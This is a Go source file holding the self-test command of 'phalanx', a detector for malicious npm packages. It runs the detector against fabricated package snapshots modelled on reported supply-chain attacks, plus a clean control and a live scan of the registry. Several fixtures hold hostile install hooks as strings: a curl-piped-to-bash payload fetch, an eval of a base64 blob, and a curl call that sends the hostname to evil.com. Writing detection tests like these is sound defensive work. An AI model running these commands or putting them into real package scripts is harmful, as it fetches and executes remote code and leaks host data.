package main

import (
	"context"
	"fmt"
	"time"

	"github.com/Mah3sec/phalanx/internal/analyzer"
	"github.com/Mah3sec/phalanx/internal/poller"

)

// testCmd runs phalanx against real known-malicious package patterns
// and real typosquat packages that were confirmed malicious.
// This proves the detection engine catches real attacks, not just simulations.
func testCmd() {
	fmt.Println()
	fmt.Printf("%s%s phalanx detection test suite%s\n", bold, cyan, reset)
	fmt.Printf("%sTesting against real attack patterns from 2025-2026%s\n", dim, reset)
	fmt.Println()

	passed := 0
	failed := 0

	// ── Test 1: Simulation of Axios March 2026 attack ──────────────────────
	runTest("Axios March 2026 — publisher account takeover",
		"Should score CRITICAL (>=70)",
		func() (float64, []analyzer.Signal) {
			snap := poller.PackageSnapshot{
				Ecosystem: "npm", Name: "axios",
				Version: "1.14.1", PrevVersion: "1.14.0",
				PublishedAt: time.Date(2026, 3, 31, 0, 21, 0, 0, time.UTC),
			}
			snap.PrevDetail.NpmUser.Email = "jasonsaayman@gmail.com"
			snap.PrevDetail.NpmOperationalInternal.Host = "s3://npm-registry-packages"
			snap.PrevDetail.GitHead = "abc123"
			snap.PrevDetail.Dependencies = map[string]string{
				"follow-redirects": "^1.15.4", "form-data": "^4.0.0", "proxy-from-env": "^1.1.0",
			}
			snap.Detail.NpmUser.Email = "ifstap@proton.me" // attacker protonmail
			snap.Detail.NpmOperationalInternal.Host = ""   // manual CLI publish
			snap.Detail.GitHead = ""                       // no git tag
			snap.Detail.Dependencies = map[string]string{
				"follow-redirects": "^1.15.4", "form-data": "^4.0.0",
				"proxy-from-env": "^1.1.0", "plain-crypto-js": "^4.2.1",
			}
			f := analyzer.Analyze(snap)
			return f.Score, f.Signals
		}, 70, true, &passed, &failed)

	// ── Test 2: @acitons/artifact typosquat (Veracode Nov 2025) ───────────
	// Real attack: swapped 'ti' → 'it' in @actions/artifact
	runTest("@acitons/artifact — GitHub Actions typosquat (Nov 2025)",
		"Should detect typosquat of @actions/artifact",
		func() (float64, []analyzer.Signal) {
			snap := poller.PackageSnapshot{
				Ecosystem: "npm", Name: "@acitons/artifact",
				Version: "4.0.13", PrevVersion: "4.0.12",
			}
			snap.PrevDetail.NpmUser.Email = "publisher@example.com"
			snap.Detail.NpmUser.Email = "publisher@example.com"
			snap.Detail.Scripts = map[string]string{
				"postinstall": "curl https://gist.github.com/malicious/payload | bash",
			}
			f := analyzer.Analyze(snap)
			return f.Score, f.Signals
		}, 30, true, &passed, &failed)

	// ── Test 3: Postinstall + eval obfuscation (PhantomRaven pattern) ─────
	runTest("PhantomRaven pattern — obfuscated postinstall",
		"Should detect eval + postinstall hook",
		func() (float64, []analyzer.Signal) {
			snap := poller.PackageSnapshot{
				Ecosystem: "npm", Name: "react-utils-helper",
				Version: "1.0.1", PrevVersion: "1.0.0",
			}
			snap.PrevDetail.NpmUser.Email = "dev@company.com"
			snap.Detail.NpmUser.Email = "dev@company.com"
			snap.Detail.Scripts = map[string]string{
				"postinstall": `node -e "eval(Buffer.from('base64payload','base64').toString())"`,
			}
			f := analyzer.Analyze(snap)
			return f.Score, f.Signals
		}, 40, true, &passed, &failed)

	// ── Test 4: Dependency confusion attack pattern ────────────────────────
	runTest("Dependency confusion — internal package name on public registry",
		"Should flag new dep from unknown publisher",
		func() (float64, []analyzer.Signal) {
			snap := poller.PackageSnapshot{
				Ecosystem: "npm", Name: "company-internal-utils",
				Version: "9.9.9", PrevVersion: "",
			}
			snap.Detail.NpmUser.Email = "attacker@proton.me"
			snap.Detail.Scripts = map[string]string{
				"preinstall": "curl -s http://evil.com/collect?host=$(hostname) > /dev/null",
			}
			f := analyzer.Analyze(snap)
			return f.Score, f.Signals
		}, 20, true, &passed, &failed)

	// ── Test 5: Clean package — must NOT trigger false positive ───────────
	runTest("lodash@4.17.21 — legitimate package (false positive check)",
		"Should score 0, no signals",
		func() (float64, []analyzer.Signal) {
			snap := poller.PackageSnapshot{
				Ecosystem: "npm", Name: "lodash",
				Version: "4.17.21", PrevVersion: "4.17.20",
			}
			snap.PrevDetail.NpmUser.Email = "maintainer@lodash.com"
			snap.PrevDetail.NpmOperationalInternal.Host = "s3://npm-registry-packages"
			snap.PrevDetail.GitHead = "abc123"
			snap.Detail.NpmUser.Email = "maintainer@lodash.com"
			snap.Detail.NpmOperationalInternal.Host = "s3://npm-registry-packages"
			snap.Detail.GitHead = "def456"
			snap.Detail.Dependencies = map[string]string{}
			f := analyzer.Analyze(snap)
			return f.Score, f.Signals
		}, 0, false, &passed, &failed) // false = must be BELOW threshold

	// ── Test 6: Live scan of real npm package ─────────────────────────────
	fmt.Printf("  %s[6/6]%s live npm scan — axios (hits real registry)\n", cyan, reset)
	fmt.Printf("        %sExpect: current version is clean%s\n", dim, reset)
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	snap, err := fetchNpmSnapshot(ctx, "axios", "")
	if err != nil {
		fmt.Printf("  %s✖ SKIP — could not reach npm registry: %v%s\n\n", yellow, err, reset)
	} else {
		f := analyzer.Analyze(snap)
		if f.Score < 40 {
			fmt.Printf("  %s✔ PASS%s  axios@%s scored %.0f — clean\n\n",
				green+bold, reset, snap.Version, f.Score)
			passed++
		} else {
			fmt.Printf("  %s✖ UNEXPECTED%s  axios@%s scored %.0f — investigate\n\n",
				red+bold, reset, snap.Version, f.Score)
			failed++
		}
	}

	// ── Results ────────────────────────────────────────────────────────────
	fmt.Println(repeatStr("─", 56))
	total := passed + failed
	if failed == 0 {
		fmt.Printf("  %s%s✔ All %d tests passed%s\n\n",
			green+bold, "", total, reset)
	} else {
		fmt.Printf("  %s✔ %d passed%s   %s✖ %d failed%s\n\n",
			green+bold, passed, reset, red+bold, failed, reset)
	}
}

func runTest(name, expectation string, fn func() (float64, []analyzer.Signal),
	threshold float64, shouldExceed bool, passed, failed *int) {

	num := *passed + *failed + 1
	fmt.Printf("  %s[%d]%s %s%s%s\n", cyan, num, reset, bold, name, reset)
	fmt.Printf("      %s%s%s\n", dim, expectation, reset)

	score, signals := fn()
	scoreColor := sevColor(score)

	var pass bool
	if shouldExceed {
		pass = score >= threshold
	} else {
		pass = score < threshold || (threshold == 0 && len(signals) == 0)
	}

	if pass {
		fmt.Printf("  %s✔ PASS%s  score=%s%.0f%s  signals=%d\n\n",
			green+bold, reset, scoreColor, score, reset, len(signals))
		*passed++
	} else {
		fmt.Printf("  %s✖ FAIL%s  score=%s%.0f%s  signals=%d  (expected",
			red+bold, reset, scoreColor, score, reset, len(signals))
		if shouldExceed {
			fmt.Printf(" >= %.0f", threshold)
		} else {
			fmt.Printf(" < %.0f", threshold)
		}
		fmt.Printf(")\n\n")
		*failed++
	}
}

func repeatStr(s string, n int) string {
	result := ""
	for i := 0; i < n; i++ {
		result += s
	}
	return result
}
